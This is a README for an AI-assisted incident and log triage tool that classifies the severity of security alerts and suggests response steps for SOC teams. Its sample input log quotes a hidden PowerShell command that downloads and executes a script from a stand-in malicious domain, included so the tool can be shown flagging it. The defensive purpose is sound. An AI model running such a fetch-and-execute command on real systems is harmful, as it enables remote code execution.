# Incident / Log Triage AI Agent

An AI-assisted command-line tool for automated incident response and log triage. Analyzes security logs, alerts, and event data to classify severity, provide contextual analysis, and recommend immediate actions.

## What It Does

Ingests raw security event data (logs, alerts, JSON feeds) and produces:
- Severity classification (low / medium / high / critical)
- Contextual AI analysis of the incident
- Recommended next actions for SOC team
- Indicator extraction and correlation

Purpose: accelerate incident triage in SOC environments by automating initial severity assessment and providing actionable intelligence.

## Cybersecurity Use Case

Blue-team operators can:
- Rapidly triage alert storms and reduce alert fatigue
- Automatically prioritize incident response actions
- Document incident context for forensics
- Correlate indicators across multiple alerts
- Reduce mean time to detect (MTTD) and respond (MTTR)

Example: Paste raw Windows event log entries → system classifies as "high severity" with explanation and recommended response action.

## Pipeline Overview

```
Raw Log Input (text/JSON)
    ↓
Text Cleaning & Parsing
    ↓
Feature Extraction (indicators, patterns)
    ↓
LangChain Agent (OpenAI)
    ↓
Classification (severity)
    ↓
AI Analysis & Recommendations
    ↓
Formatted Output (CLI)
```

## Setup & Run

### Requirements
- Python 3.10+
- OpenAI API key

### Installation

```bash
git clone <repo-url>
cd incident-triage-agent
python -m venv venv
source venv/bin/activate  # Windows: venv\Scripts\activate
pip install -r requirements.txt
cp .env.example .env
# Edit .env with your OpenAI API key
```

### Run CLI

```bash
python -m src.triage
```

Interactive prompt:
```
Paste log or alert (Ctrl+D or Ctrl+Z then Enter to submit):
[User pastes security log]

Analyzing...

SEVERITY: HIGH
CATEGORY: Possible Credential Theft
CONFIDENCE: 0.85

Analysis:
Multiple failed authentication attempts from unusual geographic locations 
followed by successful login. Indicators of brute-force or credential 
stuffing attack.

Recommended Actions:
1. Force password reset for affected user
2. Review account activity for data exfiltration
3. Check for lateral movement from compromised account
4. Isolate machine if network access detected
5. Notify user of potential compromise

---
Enter next log:
```

## Example Input/Output

**Input (raw log):**
```
[ALERT] Process: C:\Windows\System32\powershell.exe
Parent: explorer.exe
Command Line: powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://malicious.com/script')"
Source IP: 192.168.1.100
Timestamp: 2024-01-29 14:35:22
```

**Output:**
```
SEVERITY: CRITICAL
CATEGORY: Malware Execution / C2 Communication
CONFIDENCE: 0.98

Analysis:
Suspicious PowerShell execution with clear obfuscation flags (-nop, -w hidden)
combined with remote code execution pattern. Command downloads and executes
external script from attacker-controlled domain. Parent process (explorer.exe)
is unusual for PowerShell invocation, suggesting process injection or 
exploitation.

Indicators of Compromise:
- http://malicious.com/script (malware payload URL)
- 192.168.1.100 (potentially compromised endpoint)
- powershell.exe with hidden window flag (evasion)

Recommended Actions:
1. IMMEDIATE: Isolate endpoint from network
2. Kill powershell process and child processes
3. Obtain full process memory dump for forensics
4. Block malicious.com domain network-wide
5. Scan all endpoints for similar PowerShell activity
6. Check firewall logs for outbound connections to malicious.com
7. Preserve logs for incident investigation

Confidence: 0.98 (High certainty of malicious activity)
```

## Limitations

- Depends on OpenAI API availability and rate limits
- Classification confidence varies with log quality and detail
- No real-time streaming analysis (batch processing)
- Limited to single log per invocation (no log file ingestion in v1)
- Cannot access external threat intel feeds without custom integration
- Requires OpenAI API key (no free tier)

## Architecture

- `src/config.py` — Configuration and API setup
- `src/parser.py` — Log parsing and cleaning
- `src/classifier.py` — Severity classification logic
- `src/agent.py` — LangChain agent for analysis
- `src/triage.py` — CLI entry point
- `tests/` — Unit tests for parsers, classifiers, agents
